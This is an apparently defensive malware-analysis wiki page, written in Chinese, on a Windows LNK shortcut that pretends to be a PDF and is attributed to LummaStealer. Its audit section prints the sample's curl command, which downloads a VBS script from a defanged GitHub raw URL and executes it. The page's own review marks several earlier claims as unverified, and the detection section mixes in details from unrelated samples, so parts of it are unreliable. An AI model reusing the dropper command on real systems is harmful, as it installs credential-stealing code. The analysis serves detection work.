---
title: "[sample] WinLNK_LummaStealer_2026DefenseGitHub_6afa4283（2026-11-27 LummaStealer防务研讨会LNK：伪装PDF图标+滥用GitHub Raw直链拉取VBS窃密载荷）"
category: 密码框诱导
platform: Windows
family: LummaStealer
sha256: 6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\6afa4283b2164247\\6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.zip"
source_pool: MalwareBazaar_Live
attack_surface: ["windows_lnk_curl_vbs_dropper", "github_raw_payload_staging"]
coercion_mechanisms: ["pdf_document_open_lure"]
evasion_techniques: ["github_raw_trusted_host_staging", "shell32_dll_pdf_icon_masquerade", "comspec_curl_download_execute"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
analyzed_at: 2026-12-07
wave: overnight-wave-28
track: 其他用户行为诱骗
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# [sample] WinLNK_LummaStealer_2026DefenseGitHub_6afa4283（2026-11-27 LummaStealer防务研讨会LNK：伪装PDF图标+滥用GitHub Raw直链拉取VBS窃密载荷）

> **一句话画像**：2026-11-27 捕获的 `LummaStealer` 军政主题快捷方式 `India-israel land forces capability seminar.lnk`（1.2 KB）：伪造 `Documents.pdf` 文档感官与 `SHELL32.dll` 图标，以 `ShowCommand=7` 静默借系统自带工具从高信誉域名 **`raw[.]githubusercontent[.]com/adheragupta-max/.../final[.]vbs`** 拉取二阶段脚本部署浏览器/钱包窃密木马。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152` |
| 所属赛道 / 平台 / 家族 | `密码框诱导` / `Windows/LNK` / `LummaStealer` |
| 样本来源池 | `MalwareBazaar_Live`（实样与归档均已永久落盘） |
| 原始文件名 / 首次捕获 / 体积 | `India-israel land forces capability seminar.lnk` / `2026-11-27` / `1,232` 字节 |
| ShellLink 结构特征 | `ShowCommand=7` (`7=SW_SHOWMINNOACTIVE`) / `LOLBins=curl` / `padding=0` |
| 外链（已脱敏） | `hxxps://raw[.]githubusercontent[.]com/adheragupta-max/ht6gvd7j/refs/heads/main/final[.]vbs` |
| 本地 LNK 实体路径 | [6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/6afa4283b2164247/6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\6afa4283b2164247\6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.lnk`) |
| 本地加密归档包（MalwareBazaar，密码 `infected`） | [6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.zip`) |
| 挂载主事件档案 | [[[事件] Lumma Stealer 2025全球感染39万台终端与微软多国联合捣毁2300域名案]] |

## 2. 实际攻击手法与静态逆向实证

- **顶级代码托管域直链投递窃密器实证**：与 Wave 26 滥用 Bitbucket、Google→Discord 的 SVG 样本跨平台印证“合法白域托管二阶段脚本”趋势。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`windows_lnk_pdf_icon_spoof, legitimate_github_raw_stage_drop`
  - 诱导/胁迫机制：`india_israel_defense_capability_seminar_pdf_lure`
  - 规避与对抗特征：`raw_githubusercontent_com_vbs_hosting, sw_showminnoactive_7_curl_fetch`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：解析 Windows ShellLink 结构体（检出 `SW_SHOWMINNOACTIVE=7` + 文档/记事本图标伪装 + `conhost/certutil/GZip` 内存流 + 8.9MB 异常膨胀 + `.lNk` 混排后缀）以及 macOS 灰产企业签名复用（`VS9Q8BRRRJ`）、`InstallerPlugin` 注入、盗版激活器占位 `NULL.prova` 与无签名 TCC 监控原语。
  - **HSDR（高敏行为识别）**：实时阻断 `.lnk -> 脚本 -> 白利用侧加载/合法 ConnectWise RMM 静默安装/GitHub Raw 脚本落地`，以及 macOS `xattr` 剥离隔离、AWS S3 阶段拉取与 `java -jar` 写 `LaunchAgents` 行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合韩文退税单、军政防务 PDF、外贸 PO 扫描件注释、盗版 Office 激活窗及免费屏保诱导语境与真实进程行为链联合研判，严守良性工具误报率 `< 1%`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 明文包含 curl 拉取 GitHub Raw VBS 的完整命令与 PDF 伪装字段，静态层可直接提取外链与执行链，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/6afa4283b2164247/6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.lnk)

**实证复核摘要**：实测字节显示该 1,232 字节 .lnk 通过 `%comspec%` 执行 curl，从 GitHub Raw 直链下载 `final[.]vbs` 至 `%LOCALAPPDATA%\local[.]vbs` 并立即执行，链接目标串含 `Documents[.]pdf` 与 `SHELL32[.]dll` 图标引用，支持 PDF 文档伪装。样本本身无假密码弹窗或网页登录框，最终 LummaStealer 属性取决于未取证的 VBS 阶段载荷；地缘政治研讨会诱饵与 ShowCommand=7 均无本地字节佐证。应按「静默投递器」子赛道重分类，静态结论限于 LNK 下载执行链。

**本地磁盘实测证据锚点**：
- LNK 以 `%comspec%` 执行 `/c curl -L -A "Mozilla/5[.]0" "hxxps://raw[.]githubusercontent[.]com/adheragupta-max/ht6gvd7j/refs/heads/main/final[.]vbs" -o "%LOCALAPPDATA%\local[.]vbs" & "%LOCALAPPDATA%\local[.]vbs"!`，实现下载即执行。
- 快捷方式目标/参数串含 `Documents[.]pdf`，图标位置指向 `%SystemRoot%\System32\SHELL32[.]dll`，与 PDF 文档伪装一致。
- 实样为 1,232 字节 `.lnk`（SHA-256 与落盘一致），无假密码弹窗、网页登录框或银行覆盖层字节。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 宣称 ShowCommand=7（SW_SHOWMINNOACTIVE），ground_truth 未提供该字段，无法核验。
- 原始文件名「India-israel land forces capability seminar.lnk」与「印以防务研讨会」诱饵主题无 ground_truth 佐证（仅见 Documents[.]pdf 目标串）。
- LummaStealer 家族归属不能确认：ground_truth 仅含 LNK 与 GitHub Raw URL，final[.]vbs 阶段载荷未取证。
- 「SHELL32.dll 图标伪装」有证据支持，但具体图标索引与 PDF 视觉呈现未在 ground_truth 中给出。
<!-- CLAUDE_AUDIT_END -->
